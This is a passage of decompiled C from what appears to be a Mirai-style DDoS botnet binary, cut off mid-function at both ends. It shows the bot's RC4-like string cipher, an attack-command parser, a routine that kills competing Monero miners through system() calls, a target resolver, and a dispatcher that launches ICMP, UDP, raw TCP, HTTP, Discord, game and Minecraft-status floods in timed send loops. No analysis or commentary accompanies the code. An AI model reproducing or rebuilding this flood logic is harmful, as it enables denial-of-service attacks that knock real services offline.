      uVar11 = (uVar7 & 0xff) + (uVar3 * bVar8 >> 0x18) + uVar11 & 0xff;
      *pbVar9 = *(byte *)((int)local_240 + uVar11);
      *(byte *)((int)local_240 + uVar11) = bVar2;
    } while (pbVar13 != pbVar9);
  } while (iVar14 != local_244);
  pvVar4 = memcpy_ifunc(auStack_12c,local_240,0x100);
  if (param_3 != 0) {
    uVar11 = 0;
    pbVar9 = (byte *)(param_1 + -1);
    pbVar13 = (byte *)(param_2 + -1);
    uVar10 = 1;
    uVar3 = 0;
    uVar7 = 0;
    do {
      uVar10 = (int)uVar10 >> 0x1f & 0xd800a4U ^ (uVar10 >> 0x1f | uVar10 << 1);
      pbVar9 = pbVar9 + 1;
      bVar8 = *pbVar9;
      uVar7 = uVar7 + 1 & 0xff;
      bVar2 = *(byte *)((int)pvVar4 + uVar7);
      uVar3 = uVar3 + bVar2 & 0xff;
      uVar5 = uVar7 + uVar3 & 0xff;
      bVar1 = *(byte *)((int)pvVar4 + uVar5);
      *(undefined1 *)((int)pvVar4 + uVar7) = *(undefined1 *)((int)pvVar4 + uVar3);
      uVar11 = uVar11 + bVar1 & 0xff;
      *(byte *)((int)pvVar4 + uVar3) = bVar2;
      uVar5 = (*(byte *)((int)pvVar4 +
                        (uint)(byte)(*(char *)((int)pvVar4 + (uVar3 + uVar11 & 0xff)) +
                                    *(char *)((int)pvVar4 + uVar5))) ^ uVar10) & 0xff;
      pbVar13 = pbVar13 + 1;
      *pbVar13 = bVar8 ^ ((byte)(uVar5 >> 5) | (byte)(uVar5 << 3)) ^ (byte)(uVar5 >> 4);
    } while (pbVar9 != (byte *)(param_3 + param_1 + -1));
  }
  if (**(int **)(DAT_00011db0 + 0x11d7e + DAT_00011dac) == local_2c) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: teax_encrypt @ 00011db4
// ---------------------------------------------------------

void teax_encrypt(undefined4 param_1,undefined4 param_2)

{
  teax_process(param_1,param_1,param_2);
  return;
}


// ---------------------------------------------------------
// Function: qv3_flood_parse @ 00011dbc
// ---------------------------------------------------------

undefined4 qv3_flood_parse(uint *param_1,int param_2,uint *param_3)

{
  byte bVar1;
  uint uVar2;
  uint *puVar3;
  uint *puVar4;
  size_t __n;
  uint uVar5;
  uint *puVar6;
  uint uVar7;
  void *pvVar8;
  uint *puVar9;
  uint *puVar10;
  byte bVar11;
  bool bVar12;
  bool bVar13;
  
  memset(param_3,0,0x490c);
  puVar10 = (uint *)(param_2 + (int)param_1);
  puVar9 = param_1 + 1;
  bVar12 = puVar10 < puVar9;
  if (bVar12) {
    uVar5 = 0;
    puVar9 = param_1;
  }
  else {
    uVar5 = *param_1;
  }
  puVar3 = (uint *)((int)puVar9 + 1);
  if (!bVar12) {
    uVar5 = uVar5 << 0x18 | (uVar5 >> 8 & 0xff) << 0x10 | (uVar5 >> 0x10 & 0xff) << 8 |
            uVar5 >> 0x18;
  }
  *param_3 = uVar5;
  if (puVar10 < puVar3) {
    *(undefined1 *)(param_3 + 1) = 0;
    puVar6 = puVar9 + 1;
    if (puVar10 < puVar9 + 1) {
      param_3[2] = 0;
      return 0;
    }
  }
  else {
    puVar6 = (uint *)((int)puVar9 + 5);
    *(byte *)(param_3 + 1) = (byte)*puVar9;
    puVar9 = puVar3;
    if (puVar10 < puVar6) {
      uVar5 = 0;
      goto LAB_00011dfe;
    }
  }
  puVar3 = puVar6;
  uVar5 = *puVar9;
  uVar5 = uVar5 << 0x18 | (uVar5 >> 8 & 0xff) << 0x10 | (uVar5 >> 0x10 & 0xff) << 8 | uVar5 >> 0x18;
LAB_00011dfe:
  param_3[2] = uVar5;
  if (puVar10 < (uint *)((int)puVar3 + 1)) {
    return 0;
  }
  puVar9 = (uint *)((int)puVar3 + 2);
  uVar5 = (uint)(byte)*puVar3;
  *(byte *)(param_3 + 3) = (byte)*puVar3;
  if (puVar10 < puVar9) {
    if (uVar5 == 0) {
      return 0;
    }
    bVar11 = 0;
    puVar9 = (uint *)((int)puVar3 + 1);
  }
  else {
    bVar11 = *(byte *)((int)puVar3 + 1);
    *(byte *)(param_3 + 0x202) = bVar11;
    if (uVar5 == 0) {
LAB_00011e62:
      if (0x20 < bVar11) {
        return 0xffffffff;
      }
      if ((char)param_3[0x202] == '\0') {
        return 0;
      }
      uVar5 = 0;
      pvVar8 = (void *)((int)param_3 + 0x80d);
      do {
        puVar3 = (uint *)((int)puVar9 + 1);
        if (puVar10 < puVar3) {
          *(undefined1 *)((int)pvVar8 + -1) = 0;
          puVar6 = puVar9 + 1;
          puVar4 = puVar9;
          if (puVar10 < puVar9 + 1) {
            if (puVar10 < puVar9) {
              return 0xffffffff;
            }
            __n = 0;
            puVar3 = puVar9;
          }
          else {
LAB_00011e88:
            puVar3 = puVar6;
            uVar7 = *puVar4;
            __n = uVar7 << 0x18 | (uVar7 >> 8 & 0xff) << 0x10 | (uVar7 >> 0x10 & 0xff) << 8 |
                  uVar7 >> 0x18;
            puVar9 = (uint *)((int)puVar3 + __n);
            bVar13 = puVar10 <= puVar9;
            bVar12 = puVar9 == puVar10;
            if (!bVar13 || bVar12) {
              bVar13 = 0x1ff < __n;
              bVar12 = __n == 0x200;
            }
            if (bVar13 && !bVar12) {
              return 0xffffffff;
            }
          }
        }
        else {
          *(byte *)((int)pvVar8 + -1) = (byte)*puVar9;
          puVar6 = (uint *)((int)puVar9 + 5);
          puVar4 = puVar3;
          if ((uint *)((int)puVar9 + 5) <= puVar10) goto LAB_00011e88;
          __n = 0;
          puVar9 = puVar3;
        }
        *(size_t *)((int)pvVar8 + 0x203) = __n;
        pvVar8 = memcpy_ifunc(pvVar8,puVar3,__n);
        uVar5 = uVar5 + 1;
        pvVar8 = (void *)((int)pvVar8 + 0x208);
        if ((byte)param_3[0x202] <= uVar5) {
          return 0;
        }
      } while( true );
    }
  }
  if ((uint *)((int)puVar9 + 5) <= puVar10) {
    uVar7 = 0;
    do {
      puVar3 = puVar9 + 1;
      bVar12 = puVar10 < puVar3;
      if (bVar12) {
        uVar2 = 0;
        puVar3 = puVar9;
      }
      else {
        uVar2 = *puVar9;
      }
      puVar9 = (uint *)((int)puVar3 + 1);
      if (!bVar12) {
        uVar2 = uVar2 << 0x18 | (uVar2 >> 8 & 0xff) << 0x10 | (uVar2 >> 0x10 & 0xff) << 8 |
                uVar2 >> 0x18;
      }
      param_3[uVar7 * 2 + 4] = uVar2;
      if (puVar10 < puVar9) {
        bVar1 = 0;
        puVar9 = puVar3;
      }
      else {
        bVar1 = (byte)*puVar3;
      }
      *(byte *)(param_3 + uVar7 * 2 + 5) = bVar1;
      uVar7 = uVar7 + 1;
      if (uVar5 <= uVar7) goto LAB_00011e62;
    } while ((uint *)((int)puVar9 + 5) <= puVar10);
  }
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: qv3_flood_dump @ 00011f08
// ---------------------------------------------------------

void qv3_flood_dump(undefined4 *param_1)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  undefined4 *puVar4;
  int iVar5;
  
  uVar1 = (uint)*(byte *)(param_1 + 0x202);
  uVar2 = (uint)*(byte *)(param_1 + 3);
  ___printf_chk(2,DAT_00011f94 + 0x11f1c,*param_1,*(undefined1 *)(param_1 + 1),param_1[2],uVar2,
                uVar1);
  if (*(char *)(param_1 + 3) != '\0') {
    uVar3 = 0;
    iVar5 = DAT_00011f98 + 0x11f42;
    do {
      ___printf_chk(2,iVar5,uVar3,param_1[uVar3 * 2 + 4],*(undefined1 *)(param_1 + uVar3 * 2 + 5),
                    uVar2,uVar1);
      uVar3 = uVar3 + 1;
    } while (uVar3 < *(byte *)(param_1 + 3));
  }
  if (*(char *)(param_1 + 0x202) != '\0') {
    uVar3 = 0;
    iVar5 = DAT_00011f9c + 0x11f6e;
    puVar4 = param_1;
    do {
      ___printf_chk(2,iVar5,uVar3,*(undefined1 *)(puVar4 + 0x203),puVar4[0x284],uVar2,uVar1);
      uVar3 = uVar3 + 1;
      puVar4 = puVar4 + 0x82;
    } while (uVar3 < *(byte *)(param_1 + 0x202));
  }
  return;
}


// ---------------------------------------------------------
// Function: monero_kill @ 0001212c
// ---------------------------------------------------------

void monero_kill(void)

{
  int *piVar1;
  int local_28 [5];
  int local_14 [2];
  int *piVar2;
  
  local_14[0] = **(int **)(DAT_00012198 + 0x12136 + DAT_0001219c);
  local_28[0] = *(int *)(DAT_000121a0 + 0x1213e);
  local_28[1] = *(undefined4 *)(DAT_000121a0 + 0x12142);
  local_28[2] = *(undefined4 *)(DAT_000121a0 + 0x12146);
  local_28[3] = *(undefined4 *)(DAT_000121a0 + 0x1214a);
  local_28[4] = *(undefined4 *)(DAT_000121a0 + 0x1214e);
  piVar1 = local_28;
  do {
    piVar2 = piVar1 + 1;
    system((char *)*piVar1);
    piVar1 = piVar2;
  } while (piVar2 != local_14);
  unlink((char *)(DAT_000121a4 + 0x1216e));
  if (**(int **)(DAT_000121a8 + 0x12178 + DAT_0001219c) == local_14[0]) {
    unlink((char *)(DAT_000121ac + 0x1218a));
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: resolve_l7_ip @ 000121b0
// ---------------------------------------------------------

uint resolve_l7_ip(int param_1)

{
  addrinfo *paVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  size_t __n;
  addrinfo *local_144;
  addrinfo local_140;
  char acStack_11c [256];
  int local_1c;
  
  uVar4 = (uint)*(byte *)(param_1 + 0xc);
  local_1c = **(int **)(DAT_00012294 + 0x121bc + DAT_00012298);
  if (uVar4 != 0) {
    uVar4 = *(uint *)(param_1 + 0x10);
  }
  if (*(byte *)(param_1 + 0x808) != 0) {
    uVar3 = 0;
    iVar2 = param_1;
    do {
      if (*(char *)(iVar2 + 0x80c) == '\x10') {
        __n = *(size_t *)(param_1 + uVar3 * 0x208 + 0xa10);
        if (__n - 1 < 0xff) {
          memcpy_ifunc(acStack_11c,(void *)(param_1 + uVar3 * 0x208 + 0x80d),__n);
          acStack_11c[__n] = '\0';
          paVar1 = (addrinfo *)inet_aton(acStack_11c,(in_addr *)&local_140);
          if (paVar1 == (addrinfo *)0x0) {
            local_144 = paVar1;
            memset(&local_140,0,0x20);
            local_140.ai_family = 2;
            local_140.ai_socktype = 1;
            iVar2 = getaddrinfo(acStack_11c,(char *)0x0,&local_140,&local_144);
            if (iVar2 == 0) {
              if (local_144 != (addrinfo *)0x0) {
                uVar4 = *(uint *)(local_144->ai_addr->sa_data + 2);
                uVar4 = uVar4 << 0x18 | (uVar4 >> 8 & 0xff) << 0x10 | (uVar4 >> 0x10 & 0xff) << 8 |
                        uVar4 >> 0x18;
                freeaddrinfo(local_144);
              }
            }
            else if (local_144 != (addrinfo *)0x0) {
              freeaddrinfo(local_144);
            }
          }
          else {
            uVar4 = local_140.ai_flags << 0x18 | ((uint)local_140.ai_flags >> 8 & 0xff) << 0x10 |
                    ((uint)local_140.ai_flags >> 0x10 & 0xff) << 8 |
                    (uint)local_140.ai_flags >> 0x18;
          }
        }
        break;
      }
      uVar3 = uVar3 + 1;
      iVar2 = iVar2 + 0x208;
    } while (uVar3 != *(byte *)(param_1 + 0x808));
  }
  if (**(int **)(DAT_0001229c + 0x12208 + DAT_00012298) == local_1c) {
    return uVar4;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: qv3_attack_exec @ 00014270
// ---------------------------------------------------------

undefined4 qv3_attack_exec(uint *param_1)

{
  undefined1 uVar1;
  ushort uVar2;
  undefined2 uVar3;
  undefined2 uVar4;
  undefined4 uVar5;
  uint uVar6;
  __useconds_t _Var7;
  int iVar8;
  int iVar9;
  int iVar10;
  undefined4 uVar11;
  int iVar12;
  __useconds_t __useconds;
  size_t sVar13;
  uint *puVar14;
  uint uVar15;
  ushort uVar16;
  uint uVar17;
  uint uVar18;
  undefined4 uVar19;
  undefined4 uVar20;
  uint uVar21;
  uint uVar22;
  uint uVar23;
  bool bVar24;
  uint uVar25;
  byte *pbVar26;
  char *__s;
  undefined8 uVar27;
  uint local_f0;
  ushort local_e8;
  undefined4 local_d4;
  ushort local_d0 [4];
  sockaddr local_c8;
  int iStack_b8;
  int local_b4;
  int iStack_b0;
  byte local_ac;
  byte bStack_ab;
  undefined2 uStack_aa;
  undefined1 local_a8;
  undefined1 uStack_a7;
  undefined1 uStack_a6;
  undefined1 uStack_a5;
  undefined1 uStack_a4;
  undefined1 uStack_a3;
  undefined2 uStack_a2;
  undefined4 uStack_a0;
  byte bStack_9c;
  byte bStack_9b;
  ushort uStack_9a;
  undefined1 uStack_98;
  undefined1 uStack_97;
  ushort local_96;
  byte bStack_94;
  byte abStack_93 [11];
  undefined2 local_88;
  int local_2c;
  
  local_2c = **(int **)(DAT_00014f68 + 0x1427c + DAT_00014f6c);
  switch((char)param_1[1]) {
  case '\x02':
  case '\"':
    if (**(int **)(DAT_00014f7c + 0x14354 + DAT_00014f6c) == local_2c) {
      uVar5 = 1;
LAB_00014368:
      uVar5 = atk_tcp_raw(param_1,uVar5);
      return uVar5;
    }
    break;
  case '\x03':
    if (**(int **)(DAT_00014fb0 + 0x14bb0 + DAT_00014f6c) == local_2c) {
      uVar5 = 0;
      goto LAB_00014368;
    }
    break;
  case '\x04':
  case '\x05':
  case '\t':
  case '\v':
    if (**(int **)(DAT_00014f70 + 0x142e8 + DAT_00014f6c) == local_2c) {
      uVar5 = atk_app_socket();
      return uVar5;
    }
    break;
  default:
    if (**(int **)(DAT_00014f80 + 0x1437e + DAT_00014f6c) == local_2c) {
      uVar5 = atk_udp();
      return uVar5;
    }
    break;
  case '\b':
    if ((char)param_1[3] == '\0') {
      rand_next();
    }
    else {
      uVar6 = param_1[4];
      uVar4 = rand_next();
      if ((uVar6 != 0) && (iVar8 = socket(2,3,1), -1 < iVar8)) {
        iVar9 = now_ms();
        uVar17 = param_1[2];
        while (uVar21 = now_ms(), uVar21 < uVar17 * 1000 + iVar9) {
          uVar3 = rand_next();
          uStack_a4 = 0;
          uStack_a6 = (undefined1)((ushort)uVar3 >> 8);
          uStack_a5 = (undefined1)uVar3;
          bStack_ab = 0;
          uStack_aa = 0;
          bStack_9b = 0;
          uStack_9a = 0;
          local_a8 = (undefined1)((ushort)uVar4 >> 8);
          uStack_a7 = (undefined1)uVar4;
          uStack_a3 = 0;
          uStack_a2 = 0;
          uStack_a0 = 0;
          bStack_9c = 0;
          uStack_98 = 0;
          uStack_97 = 0;
          local_96 = 0;
          local_ac = 8;
          rand_str(&uStack_a4,0x10);
          uStack_aa = checksum_generic(&local_ac,0x18);
          local_c8.sa_data[0] = '\0';
          local_c8.sa_data[1] = '\0';
          local_c8.sa_data[6] = '\0';
          local_c8.sa_data[7] = '\0';
          local_c8.sa_family = 2;
          local_c8.sa_data._4_2_ = (ushort)((uVar6 << 0x18) >> 0x10) | (ushort)(uVar6 >> 8) & 0xff;
          local_c8.sa_data._2_2_ =
               (ushort)((uVar6 >> 0x10 & 0xff) << 8) | (ushort)(byte)(uVar6 >> 0x18);
          local_c8.sa_data[0xc] = '\0';
          local_c8.sa_data[0xd] = '\0';
          local_c8.sa_data[8] = '\0';
          local_c8.sa_data[9] = '\0';
          local_c8.sa_data[10] = '\0';
          local_c8.sa_data[0xb] = '\0';
          sendto(iVar8,&local_ac,0x18,0,&local_c8,0x10);
        }
        close(iVar8);
        goto LAB_00014c08;
      }
    }
    goto LAB_00014fdc;
  case '\n':
    uVar6 = (uint)(byte)param_1[0x202];
    if ((char)param_1[3] == '\0') {
      uVar17 = 0;
      if (uVar6 == 0) goto LAB_00014fdc;
LAB_000143ce:
      uVar21 = 0;
      puVar14 = param_1;
      do {
        if ((char)puVar14[0x203] == '\0') {
          if (1 < param_1[uVar21 * 0x82 + 0x284]) {
            uVar2 = *(ushort *)((int)param_1 + uVar21 * 0x208 + 0x80d);
            uVar16 = 0x63dd;
            if (uVar2 != 0) {
              uVar16 = uVar2 << 8 | uVar2 >> 8;
            }
            goto LAB_0001440c;
          }
          break;
        }
        uVar21 = uVar21 + 1;
        puVar14 = puVar14 + 0x82;
      } while (uVar21 != uVar6);
    }
    else {
      uVar17 = param_1[4];
      if (uVar6 != 0) goto LAB_000143ce;
    }
    uVar16 = 0x50;
LAB_0001440c:
    uVar27 = prop_int(param_1,2,0x2ff);
    if (uVar17 != 0) {
      __snprintf_chk(&local_ac,0x20,(int)((ulonglong)uVar27 >> 0x20),0x20,DAT_00014f88 + 0x14430,
                     uVar17 >> 0x18,(uVar17 << 8) >> 0x18,(uVar17 << 0x10) >> 0x18,uVar17 & 0xff);
      iVar8 = now_ms();
      uVar6 = param_1[2];
      while (uVar17 = now_ms(), uVar17 < uVar6 * 1000 + iVar8) {
        mc_status(&local_ac,uVar16,(int)uVar27,1);
        mc_status(&local_ac,uVar16,(int)uVar27,0);
        sleep_ms(5);
      }
      goto LAB_00014c08;
    }
    goto LAB_00014fdc;
  case '\f':
    uVar6 = (uint)(byte)param_1[0x202];
    if ((char)param_1[3] == '\0') {
      uVar17 = 0;
      if (uVar6 == 0) goto LAB_00014fdc;
LAB_00014c6a:
      uVar21 = 0;
      puVar14 = param_1;
      do {
        if ((char)puVar14[0x203] == '\0') {
          if (1 < param_1[uVar21 * 0x82 + 0x284]) {
            uVar2 = *(ushort *)((int)param_1 + uVar21 * 0x208 + 0x80d);
            uVar6 = 0x4abc;
            if (uVar2 != 0) {
              uVar6 = (uVar2 & 0xff) << 8 | (uint)(uVar2 >> 8);
            }
            goto LAB_00014ca8;
          }
          break;
        }
        uVar21 = uVar21 + 1;
        puVar14 = puVar14 + 0x82;
      } while (uVar21 != uVar6);
    }
    else {
      uVar17 = param_1[4];
      if (uVar6 != 0) goto LAB_00014c6a;
    }
    uVar6 = 0x50;
LAB_00014ca8:
    if ((uVar17 != 0) && (iVar8 = socket(2,2,0x11), -1 < iVar8)) {
      local_c8.sa_data._0_2_ = (ushort)((uVar6 & 0xff) << 8) | (ushort)(uVar6 >> 8);
      local_c8.sa_data._4_2_ = (ushort)((uVar17 << 0x18) >> 0x10) | (ushort)(uVar17 >> 8) & 0xff;
      local_c8.sa_data._2_2_ =
           (ushort)((uVar17 >> 0x10 & 0xff) << 8) | (ushort)(byte)(uVar17 >> 0x18);
      local_c8.sa_family = 2;
      local_c8.sa_data[6] = '\0';
      local_c8.sa_data[7] = '\0';
      local_c8.sa_data[8] = '\0';
      local_c8.sa_data[9] = '\0';
      local_c8.sa_data[10] = '\0';
      local_c8.sa_data[0xb] = '\0';
      local_c8.sa_data[0xc] = '\0';
      local_c8.sa_data[0xd] = '\0';
      iVar12 = now_ms();
      iVar10 = DAT_00014fcc;
      iVar9 = DAT_00014fc8;
      uVar6 = param_1[2];
      bVar24 = false;
      while (uVar17 = now_ms(), uVar17 < uVar6 * 1000 + iVar12) {
        if (bVar24) {
          sVar13 = 0x22;
          uVar5 = *(undefined4 *)(iVar9 + 0x14d94);
          uVar11 = *(undefined4 *)(iVar9 + 0x14d98);
          uVar19 = *(undefined4 *)(iVar9 + 0x14d9c);
          uStack_a0 = *(undefined4 *)(iVar9 + 0x14da0);
          local_ac = (byte)uVar5;
          bStack_ab = (byte)((uint)uVar5 >> 8);
          uStack_aa = (undefined2)((uint)uVar5 >> 0x10);
          local_a8 = (undefined1)uVar11;
          uStack_a7 = (undefined1)((uint)uVar11 >> 8);
          uStack_a6 = (undefined1)((uint)uVar11 >> 0x10);
          uStack_a5 = (undefined1)((uint)uVar11 >> 0x18);
          uStack_a4 = (undefined1)uVar19;
          uStack_a3 = (undefined1)((uint)uVar19 >> 8);
          uStack_a2 = (undefined2)((uint)uVar19 >> 0x10);
          bStack_9c = (byte)*(undefined4 *)(iVar9 + 0x14da4);
          bStack_9b = (byte)((uint)*(undefined4 *)(iVar9 + 0x14da4) >> 8);
          uStack_9a = 0;
          uStack_98 = 0;
          uStack_97 = 0;
          local_96 = 0;
          bStack_94 = 0;
          abStack_93[0] = 0;
          abStack_93[1] = 0;
          abStack_93[2] = 0;
          abStack_93[3] = 0;
          abStack_93[4] = 0;
          abStack_93[5] = 0;
          abStack_93[6] = 0;
          abStack_93[7] = 0;
          abStack_93[8] = 0;
        }
        else {
          local_ac = 1;
          uVar17 = now_ms();
          uVar21 = 0x38;
          pbVar26 = &local_ac;
          do {
            uVar15 = 0x20 - uVar21;
            uVar25 = uVar21 - 0x20;
            uVar18 = uVar21 & 0xff;
            uVar21 = uVar21 - 8;
            pbVar26 = pbVar26 + 1;
            *pbVar26 = (byte)(uVar17 >> uVar18) | (byte)(0 << (uVar15 & 0xff)) |
                       (byte)(0 >> (uVar25 & 0xff));
          } while (uVar21 != 0xfffffff8);
          pbVar26 = &bStack_94;
          uVar17 = 0x38;
          uVar21 = *param_1;
          uVar5 = *(undefined4 *)(iVar10 + 0x14d86);
          uVar11 = *(undefined4 *)(iVar10 + 0x14d8e);
          uVar19 = *(undefined4 *)(iVar10 + 0x14d92);
          uStack_a3 = (undefined1)uVar5;
          uStack_a2 = (undefined2)((uint)uVar5 >> 8);
          uStack_a0._1_3_ = (undefined3)*(undefined4 *)(iVar10 + 0x14d8a);
          uStack_a0 = CONCAT31(uStack_a0._1_3_,(char)((uint)uVar5 >> 0x18));
          bStack_9c = (byte)((uint)*(undefined4 *)(iVar10 + 0x14d8a) >> 0x18);
          bStack_9b = (byte)uVar11;
          uStack_9a = (ushort)((uint)uVar11 >> 8);
          uStack_98 = (undefined1)((uint)uVar11 >> 0x18);
          uStack_97 = (undefined1)uVar19;
          local_96 = (ushort)((uint)uVar19 >> 8);
          bStack_94 = (byte)((uint)uVar19 >> 0x18);
          do {
            uVar25 = 0x20 - uVar17;
            uVar15 = uVar17 - 0x20;
            uVar18 = uVar17 & 0xff;
            uVar17 = uVar17 - 8;
            pbVar26 = pbVar26 + 1;
            *pbVar26 = (byte)(uVar21 >> uVar18) | (byte)(0 << (uVar25 & 0xff)) |
                       (byte)(0 >> (uVar15 & 0xff));
          } while (uVar17 != 0xfffffff8);
          sVar13 = 0x21;
        }
        sendto(iVar8,&local_ac,sVar13,0,&local_c8,0x10);
        bVar24 = (bool)(bVar24 ^ 1);
      }
LAB_00014e40:
      close(iVar8);
      goto LAB_00014c08;
    }
    goto LAB_00014fdc;
  case '\r':
    if (**(int **)(DAT_00014fc0 + 0x14c36 + DAT_00014f6c) == local_2c) {
      uVar5 = atk_udp_fixed(param_1,DAT_00014fc4 + 0x14d04,0x19,200);
      return uVar5;
    }
    break;
  case '\x0e':
    uVar5 = now_ms();
    local_ac = 0;
    bStack_ab = 0;
    uStack_aa = 0;
    uStack_a3 = 0;
    uStack_a2 = 0;
    uStack_a0 = 0;
    bStack_9c = 0;
    bStack_9b = 0;
    uStack_9a = 0;
    local_a8 = 1;
    uStack_a4 = (undefined1)uVar5;
    uStack_a7 = (undefined1)((uint)uVar5 >> 0x18);
    uStack_a6 = (undefined1)((uint)uVar5 >> 0x10);
    uStack_a5 = (undefined1)((uint)uVar5 >> 8);
    uVar5 = atk_udp_fixed(param_1,&local_ac,0x14,100);
    goto LAB_000147a8;
  case '\x0f':
  case '\x1c':
    if (**(int **)(DAT_00014f74 + 0x1430c + DAT_00014f6c) == local_2c) {
      uVar5 = atk_discord();
      return uVar5;
    }
    break;
  case '\x10':
    if (**(int **)(DAT_00014fbc + 0x14c1a + DAT_00014f6c) == local_2c) {
      uVar5 = 0;
LAB_00014ab8:
      uVar5 = atk_http(param_1,uVar5,0,0);
      return uVar5;
    }
    break;
  case '\x11':
    if (**(int **)(DAT_00014fa8 + 0x14aa6 + DAT_00014f6c) == local_2c) {
      uVar5 = 1;
      goto LAB_00014ab8;
    }
    break;
  case '\x12':
    if (**(int **)(DAT_00014f84 + 0x143a2 + DAT_00014f6c) == local_2c) {
      uVar5 = atk_monero();
      return uVar5;
    }
    break;
  case '\x13':
    monero_kill();
    goto LAB_00014c08;
  case '\x14':
    if (**(int **)(DAT_00014fa4 + 0x14a82 + DAT_00014f6c) == local_2c) {
      uVar5 = atk_udp_pps();
      return uVar5;
    }
    break;
  case '\x15':
    if (**(int **)(DAT_00014fa0 + 0x14a5e + DAT_00014f6c) == local_2c) {
      uVar5 = atk_udp_game();
      return uVar5;
    }
    break;
  case '\x16':
  case '\x1a':
    if (**(int **)(DAT_00014f78 + 0x14330 + DAT_00014f6c) == local_2c) {
      uVar5 = atk_http_pp_constprop_0();
      return uVar5;
    }
    break;
  case '\x17':
    if (**(int **)(DAT_00014fb4 + 0x14bd0 + DAT_00014f6c) == local_2c) {
      uVar5 = atk_udmux();
      return uVar5;
    }
    break;
  case '\x18':
    uVar6 = (uint)(byte)param_1[0x202];
    if ((char)param_1[3] == '\0') {
      uVar17 = 0;
      if (uVar6 == 0) goto LAB_00014fdc;
LAB_00014906:
      uVar21 = 0;
      puVar14 = param_1;
      do {
        if ((char)puVar14[0x203] == '\0') {
          if (1 < param_1[uVar21 * 0x82 + 0x284]) {
            uVar2 = *(ushort *)((int)param_1 + uVar21 * 0x208 + 0x80d);
            uVar6 = 0xd188;
            if (uVar2 != 0) {
              uVar6 = (uVar2 & 0xff) << 8 | (uint)(uVar2 >> 8);
            }
            goto LAB_00014944;
          }
          break;
        }
        uVar21 = uVar21 + 1;
        puVar14 = puVar14 + 0x82;
      } while (uVar21 != uVar6);
    }
    else {
      uVar17 = param_1[4];
      if (uVar6 != 0) goto LAB_00014906;
    }
    uVar6 = 0x50;
LAB_00014944:
    if ((uVar17 != 0) && (iVar8 = socket(2,2,0x11), -1 < iVar8)) {
      uVar2 = (ushort)((uVar6 & 0xff) << 8) | (ushort)(uVar6 >> 8);
      local_c8.sa_data._4_2_ = (ushort)((uVar17 << 0x18) >> 0x10) | (ushort)(uVar17 >> 8) & 0xff;
      local_c8.sa_data._2_2_ =
           (ushort)((uVar17 >> 0x10 & 0xff) << 8) | (ushort)(byte)(uVar17 >> 0x18);
      local_c8.sa_data[6] = '\0';
      local_c8.sa_data[7] = '\0';
      local_c8.sa_data[8] = '\0';
      local_c8.sa_data[9] = '\0';
      local_c8.sa_data[10] = '\0';
      local_c8.sa_data[0xb] = '\0';
      local_c8.sa_data[0xc] = '\0';
      local_c8.sa_data[0xd] = '\0';
      local_c8.sa_family = 2;
      local_c8.sa_data._0_2_ = uVar2;
      iVar12 = now_ms();
      iVar10 = DAT_00014f9c;
      iVar9 = DAT_00014f98;
      uVar17 = param_1[2];
      uVar6 = 0;
      while (uVar21 = now_ms(), uVar21 < uVar17 * 1000 + iVar12) {
        uVar21 = uVar6 + 1;
        uVar6 = uVar6 & 3;
        memset(&local_ac,0,0x40);
        if (uVar6 == 0) {
          local_ac = 1;
          uVar6 = now_ms();
          uVar18 = 0x38;
          pbVar26 = &local_ac;
          do {
            uVar22 = 0x20 - uVar18;
            uVar15 = uVar18 - 0x20;
            uVar25 = uVar18 & 0xff;
            uVar18 = uVar18 - 8;
            pbVar26 = pbVar26 + 1;
            *pbVar26 = (byte)(uVar6 >> uVar25) | (byte)(0 << (uVar22 & 0xff)) |
                       (byte)(0 >> (uVar15 & 0xff));
          } while (uVar18 != 0xfffffff8);
          pbVar26 = &bStack_94;
          uVar18 = 0x38;
          uVar6 = *param_1;
          uVar5 = *(undefined4 *)((int)&DAT_00014f84 + DAT_00014fd4 + 2);
          uVar11 = *(undefined4 *)((int)&DAT_00014f88 + DAT_00014fd4 + 2);
          uVar19 = *(undefined4 *)((int)&DAT_00014f8c + DAT_00014fd4 + 2);
          uVar20 = *(undefined4 *)((int)&DAT_00014f90 + DAT_00014fd4 + 2);
          uStack_a3 = (undefined1)uVar5;
          uStack_a2 = (undefined2)((uint)uVar5 >> 8);
          uStack_a0._1_3_ = (undefined3)uVar11;
          uStack_a0 = CONCAT31(uStack_a0._1_3_,(char)((uint)uVar5 >> 0x18));
          bStack_9c = (byte)((uint)uVar11 >> 0x18);
          bStack_9b = (byte)uVar19;
          uStack_9a = (ushort)((uint)uVar19 >> 8);
          uStack_98 = (undefined1)((uint)uVar19 >> 0x18);
          uStack_97 = (undefined1)uVar20;
          local_96 = (ushort)((uint)uVar20 >> 8);
          bStack_94 = (byte)((uint)uVar20 >> 0x18);
          do {
            uVar15 = 0x20 - uVar18;
            uVar22 = uVar18 - 0x20;
            uVar25 = uVar18 & 0xff;
            uVar18 = uVar18 - 8;
            pbVar26 = pbVar26 + 1;
            *pbVar26 = (byte)(uVar6 >> uVar25) | (byte)(0 << (uVar15 & 0xff)) |
                       (byte)(0 >> (uVar22 & 0xff));
          } while (uVar18 != 0xfffffff8);
          sVar13 = 0x21;
        }
        else if (uVar6 == 1) {
          sVar13 = 0x40;
          uVar5 = *(undefined4 *)(DAT_00014fd0 + 0x14ed6);
          uVar11 = *(undefined4 *)(DAT_00014fd0 + 0x14eda);
          uVar19 = *(undefined4 *)(DAT_00014fd0 + 0x14ede);
          uStack_a0 = *(undefined4 *)(DAT_00014fd0 + 0x14ee2);
          local_ac = (byte)uVar5;
          bStack_ab = (byte)((uint)uVar5 >> 8);
          uStack_aa = (undefined2)((uint)uVar5 >> 0x10);
          local_a8 = (undefined1)uVar11;
          uStack_a7 = (undefined1)((uint)uVar11 >> 8);
          uStack_a6 = (undefined1)((uint)uVar11 >> 0x10);
          uStack_a5 = (undefined1)((uint)uVar11 >> 0x18);
          uStack_a4 = (undefined1)uVar19;
          uStack_a3 = (undefined1)((uint)uVar19 >> 8);
          uStack_a2 = (undefined2)((uint)uVar19 >> 0x10);
          bStack_9c = (byte)*(undefined4 *)(DAT_00014fd0 + 0x14ee6);
          bStack_9b = (byte)((uint)*(undefined4 *)(DAT_00014fd0 + 0x14ee6) >> 8);
        }
        else if (uVar6 == 2) {
